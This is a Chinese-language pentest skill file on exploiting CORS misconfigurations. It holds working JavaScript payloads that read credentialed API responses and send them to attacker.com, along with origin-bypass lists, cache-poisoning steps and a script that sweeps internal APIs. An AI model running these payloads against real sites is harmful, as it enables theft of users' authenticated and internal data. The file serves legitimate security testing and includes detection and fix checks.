---
name: cors-cross-origin-misconfiguration
description: >-
  CORS 配置错误——分析跨域信任、带凭证浏览器读取、origin 反射、预检策略缺陷、浏览器访问已认证 API 时用。
category: web
layer: technique
tags: [technique, web, cors, origin, misconfiguration]
---

# 技能：CORS 配置错误 — 带凭据的 Origin、反射与信任边界错误

> **加载判据**：当浏览器可以跨域访问需认证的 API 时使用本技能。
### 扩展场景

在需要以下内容时也加载 [SCENARIOS.md](./SCENARIOS.md)：
- JSONP 劫持完整攻击场景 —— 水坑攻击 + `<script>` 跨域窃取数据
- 通过 JSONP 实现蜜罐去匿名化 —— 利用社交平台 JSONP 端点识别匿名访客
- 同源策略深入解析 —— protocol/hostname/port 的定义、`document.domain` 子域放宽及其安全风险
- CORS 与 JSONP 技术对比 —— 方法、错误处理、凭据行为、迁移路径
- CORS 利用 payload —— 反射 origin 配合 `credentials: include`、通过沙箱 iframe 得到 null origin
- 双站点攻击实验模式 —— localhost:8981（目标）+ localhost:8982（攻击者）测试环境

## 1. 何时加载本技能

在以下情况加载：

- 响应包含 `Access-Control-Allow-Origin`、`Access-Control-Allow-Credentials` 或预检头
- 基于浏览器的攻击路径可能读取需认证的 API 响应
- JSON 端点看起来受 CSRF 保护但可跨域读取

## 2. 高价值配置错误检查

| 主题 | 检查内容 |
|---|---|
| 通配符配合凭据 | `Access-Control-Allow-Origin: *` 加上凭据支持，或等价的破损行为 |
| 反射 origin | 服务端回显任意 `Origin` |
| 弱白名单 | 后缀、前缀、子串、正则或大小写混合匹配错误 |
| `null` origin | 接受沙箱、file 或序列化来源的 origin |
| 预检信任 | 过宽的方法与请求头 |
| 内部 API 暴露 | 管理或租户数据可跨域读取 |

## 3. 快速分诊

1. 发送精心构造的 `Origin` 头并检查反射情况。
2. 分别在带凭据和不带凭据的情况下测试。
3. 用攻击者子域名和解析器边界情况探测白名单绕过。
4. 如果可读数据敏感，则串链到账户或租户层面的影响。

## 4. 相关路由

- 会话或 JSON 操作滥用：[csrf cross site request forgery](../csrf-cross-site-request-forgery/SKILL.md)
- OAuth token 泄露与回调绑定：[jwt oauth token attacks](../jwt-oauth-token-attacks/SKILL.md)
- API 鉴权上下文：[jwt oauth token attacks](../jwt-oauth-token-attacks/SKILL.md)
## 5. NULL ORIGIN 利用

### `Origin: null` 是如何发出的

| 上下文 | Origin 头取值 |
|---------|-------------------|
| 沙箱 iframe（`<iframe sandbox>`） | `null` |
| `data:` URI scheme | `null` |
| `file:` 协议（本地 HTML） | `null` |
| 跨域重定向链（某些浏览器） | `null` |
| 来自不透明 origin 的 `blob:` URL 中的序列化数据 | `null` |

### 利用

如果服务端把 `null` 纳入 origin 白名单或直接反射它：

```http
Access-Control-Allow-Origin: null
Access-Control-Allow-Credentials: true
```

```html
<iframe sandbox="allow-scripts allow-forms" srcdoc="
<script>
fetch('https://target.com/api/user/profile', {credentials: 'include'})
  .then(r => r.json())
  .then(d => fetch('https://attacker.com/log?data=' + btoa(JSON.stringify(d))));
</script>
"></iframe>
```

沙箱 iframe 发送 `Origin: null` → 服务端反射 `null` → 攻击者读取带凭据的响应。
## 6. 子域 XSS → CORS 绕过链

### 攻击流程

```text
1. api.target.com 上的目标 API 允许来自 *.target.com 的 CORS
2. 在任意子域上发现 XSS：blog.target.com、dev.target.com 等
3. 利用 XSS 向 api.target.com 发起带凭据的请求
4. CORS 允许该请求 → 攻击者读取敏感 API 响应
```

### PoC（通过 blog.target.com 上的 XSS 注入）

```javascript
fetch('https://api.target.com/v1/user/profile', {
    credentials: 'include'
})
.then(r => r.json())
.then(data => {
    navigator.sendBeacon('https://attacker.com/exfil',
        JSON.stringify(data));
});
```

### 为什么这样可行

- `blog.target.com` 与 `api.target.com` **同站（same-site）** → 会发送 `SameSite` cookie
- CORS 白名单包含 `*.target.com` → `Access-Control-Allow-Origin: https://blog.target.com`
- 组合起来：SameSite 绕过 + CORS 读取 = 从任意子域上的 XSS 实现完整 API 访问

### 针对该链的侦察

```text
□ 枚举子域名（amass、subfinder、crt.sh）
□ 逐一测试 XSS（存储型、反射型、DOM 型）
□ 检查 API CORS 是否接受子域 origin
□ 子域名接管的候选目标也符合条件
```## 7. VARY: ORIGIN 缓存问题

### 问题

当服务端在 `Access-Control-Allow-Origin` 中反射 `Origin`，但响应中**没有**包含 `Vary: Origin` 时，中间缓存（CDN、反向代理）可能把同一份缓存响应提供给不同 origin：

```text
1. 攻击者请求：Origin: https://attacker.com
   响应被缓存为：Access-Control-Allow-Origin: https://attacker.com

2. 受害者请求相同 URL（无 Origin 或不同 Origin）
   缓存返回带有以下头的响应：Access-Control-Allow-Origin: https://attacker.com
   → 受害者的浏览器允许 attacker.com 读取该响应（CORS 缓存投毒）
```

### 检测

```bash
# 请求 1：带攻击者 origin
curl -H "Origin: https://evil.com" https://target.com/api/data -I

# 请求 2：带合法 origin
curl -H "Origin: https://target.com" https://target.com/api/data -I

# 对比：如果两个响应都带有 Access-Control-Allow-Origin: https://evil.com
# → 缓存已被投毒，缺少 Vary: Origin
```

### 利用

```text
1. 预热缓存：发送带 Origin: https://attacker.com 的请求
2. 等待受害者访问同一缓存 URL
3. 缓存中的 ACAO 头允许 attacker.com 读取响应
4. 攻击者页面抓取该 URL → 带凭据读取缓存响应
```

### 修复验证

```text
□ 响应包含 Vary: Origin
□ 缓存键包含 Origin 头
□ 或者：Access-Control-Allow-Origin 不反射（硬编码白名单）
```## 8. REGEX 绕过模式

origin 校验中常见的有缺陷正则模式：

| 预期模式 | 缺陷 | 绕过 Origin |
|-----------------|------|---------------|
| `^https?://.*\.target\.com$` | `.*` 可匹配任意内容，包括 `-` | `https://attacker-target.com` |
| `^https?://.*target\.com$` | 子域后缺少锚点 | `https://nottarget.com`、`https://attacker.com/.target.com` |
| `target\.com`（子串匹配） | 无锚点 | `https://attacker.com?target.com` |
| `^https?://(.*\.)?target\.com$` | 缺少端口限制 | `https://target.com.attacker.com:443` |
| `^https://[a-z]+\.target\.com$` | 路径缺少结尾锚点 | 不适用（但会漏掉带 `-` 或数字的子域） |
| 存在回溯漏洞的正则 | ReDoS | `https://aaaa...aaa.target.com`（CPU 耗尽） |

### 用于 origin 校验绕过的测试 payload

```text
https://attacker.com/.target.com
https://target.com.attacker.com
https://attackertarget.com
https://target.com%60attacker.com
https://target.com%2F@attacker.com
https://attacker.com#.target.com
https://attacker.com?.target.com
null
```

### 高级：Unicode 规范化绕过

```text
https://target.com → https://ⓣarget.com（Unicode 同形异义字）
```

某些 origin 校验器在比较后才做 Unicode 规范化，而浏览器发送的是原始值 —— 也可能相反。
## 9. 内网 CORS 利用

### 场景

一个仅限内网的 API（例如 `http://192.168.1.100:8080/admin`）配置为：
```http
Access-Control-Allow-Origin: *
```

内部 API 常使用通配符 CORS，因为"只有内部用户能访问它"。

### 攻击链

```text
1. 攻击者向受害者（内部员工）发送指向 attacker.com 的链接
2. 攻击者页面中的 JavaScript 抓取内部 API：
   fetch('http://192.168.1.100:8080/admin/users')
3. CORS 允许 * → 响应可读
4. 把内部数据外带到攻击者服务器
```

```javascript
// 在 attacker.com 上 —— 从受害者浏览器访问内网 API
const internalAPIs = [
    'http://192.168.1.1/admin/config',
    'http://10.0.0.1:8080/api/users',
    'http://172.16.0.1:9200/_cat/indices',  // Elasticsearch
    'http://localhost:8500/v1/agent/members', // Consul
];

internalAPIs.forEach(url => {
    fetch(url)
        .then(r => r.text())
        .then(data => {
            navigator.sendBeacon('https://attacker.com/exfil',
                JSON.stringify({url, data}));
        })
        .catch(() => {});
});
```

### 通过 CORS 计时进行端口扫描

即使没有 `Access-Control-Allow-Origin: *`，攻击者也能推断内部服务的可用性：
- **端口开放**：连接建立 → CORS 错误（计时不同）
- **端口关闭**：连接被拒绝 → 快速报错
- **主机宕机**：超时 → 慢速报错

### 结合 DNS rebinding

```text
1. 攻击者控制 attacker.com，TTL 很短（如 0 或 1）
2. 第一次 DNS 解析：attacker.com → 攻击者的 IP（提供恶意 JS）
3. 第二次 DNS 解析：attacker.com → 192.168.1.100（内部 IP）
4. 页面上的 JavaScript 抓取 attacker.com/admin → 现在打到内部服务器
5. 同源策略得到满足（同域名） → 响应可读
```
